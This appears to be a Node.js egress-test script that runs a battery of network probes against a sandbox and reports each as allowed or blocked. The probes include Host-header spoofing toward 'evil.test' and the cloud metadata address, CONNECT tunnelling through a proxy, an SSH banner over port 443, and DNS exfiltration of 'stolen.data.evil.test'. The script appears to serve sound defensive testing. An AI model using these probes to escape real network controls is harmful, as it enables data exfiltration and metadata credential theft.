import { execFile } from "node:child_process";
import dgram from "node:dgram";
import { Resolver, lookup } from "node:dns/promises";
import { mkdtempSync } from "node:fs";
import http from "node:http";
import https from "node:https";
import net from "node:net";
import { promisify } from "node:util";

const run = promisify(execFile);
const mirror = "registry.npmjs.org";
const disguised = { host: mirror, servername: mirror, path: "/" };
const proxy = { host: "127.0.0.1", port: 3128 };

const ask = (client, options) =>
  new Promise((resolve, reject) => {
    const request = client.request({ timeout: 20000, ...options });
    const settle = ({ statusCode }) =>
      statusCode === 200 ? resolve() : reject(new Error(`status ${statusCode}`));
    request.on("response", (response) => {
      response.resume();
      settle(response);
    });
    request.on("connect", (response, socket) => {
      socket.destroy();
      settle(response);
    });
    request.on("timeout", () => request.destroy(new Error("timeout")));
    request.on("error", reject);
    request.end();
  });

const dial = (host, port) =>
  new Promise((resolve, reject) => {
    const socket = net.connect({ host, port, timeout: 3000 }, () => {
      socket.destroy();
      resolve();
    });
    socket.on("timeout", () => socket.destroy(new Error("timeout")));
    socket.on("error", reject);
  });

const tunnel = () =>
  new Promise((resolve, reject) => {
    const socket = net.connect({ host: mirror, port: 443, timeout: 15000 }, () => {
      socket.write("SSH-2.0-tunnel\r\n");
    });
    socket.on("data", (data) => (data.includes("SSH") ? resolve() : undefined));
    socket.on("timeout", () => socket.destroy(new Error("timeout")));
    socket.on("close", () => reject(new Error("closed")));
    socket.on("error", reject);
  });

const shout = () =>
  new Promise((resolve, reject) => {
    const socket = dgram.createSocket("udp4");
    socket.on("error", reject);
    socket.send("stolen.data.evil.test", 53, "8.8.8.8", (error) => {
      socket.close();
      error ? reject(error) : resolve();
    });
  });

const askResolver = () => {
  const resolver = new Resolver({ timeout: 1000, tries: 1 });
  resolver.setServers(["1.1.1.1"]);
  return resolver.resolve4("data.evil.test");
};

const python = `import urllib.request as u; u.urlopen("https://${mirror}/is-number", timeout=20).read()`;
const npm = [
  ...["view", "is-number@7.0.0", "version", "--fetch-retries=0"],
  ...["--registry", `https://${mirror}/`, "--cache", mkdtempSync("/tmp/npm-")],
];

const probes = {
  "https from node": () => ask(https, { host: mirror, path: "/is-number" }),
  "https from python": () => run("python3", ["-c", python]),
  "https from npm": () => run("npm", npm),
  "https upload": () => ask(https, { host: mirror, path: "/is-number", method: "POST" }),
  "https hidden host": () => ask(https, { ...disguised, headers: { host: "evil.test" } }),
  "https hidden metadata": () =>
    ask(https, { ...disguised, headers: { host: "169.254.169.254" } }),
  "https connect": () => ask(https, { host: mirror, path: "evil.test:443", method: "CONNECT" }),
  "https unlisted": () => ask(https, { host: "evil.test", path: "/" }),
  "opaque tunnel": tunnel,
  "proxy connect": () => ask(http, { ...proxy, path: "evil.test:443", method: "CONNECT" }),
  "proxy metadata": () => ask(http, { ...proxy, path: "http://169.254.169.254/latest/meta-data" }),
  "proxy metadata v6": () => ask(http, { ...proxy, path: "http://[fd00:ec2::254]/" }),
  "proxy private": () => ask(http, { ...proxy, path: "http://10.0.0.5/" }),
  "direct metadata": () => dial("169.254.169.254", 80),
  "direct metadata v6": () => dial("fd00:ec2::254", 80),
  "direct link local v6": () => dial("fe80::1", 80),
  "direct private": () => dial("10.0.0.5", 80),
  "direct public": () => dial("1.1.1.1", 443),
  "dns over udp": shout,
  "dns over tcp": () => dial("8.8.8.8", 53),
  "dns resolver": askResolver,
  "dns system": () => lookup("data.evil.test"),
};

console.log("network probes");
for (const [name, probe] of Object.entries(probes)) {
  try {
    await probe();
    console.log(`${name}: allowed`);
  } catch (error) {
    console.log(`${name}: blocked (${error.code ?? error.message})`);
  }
}
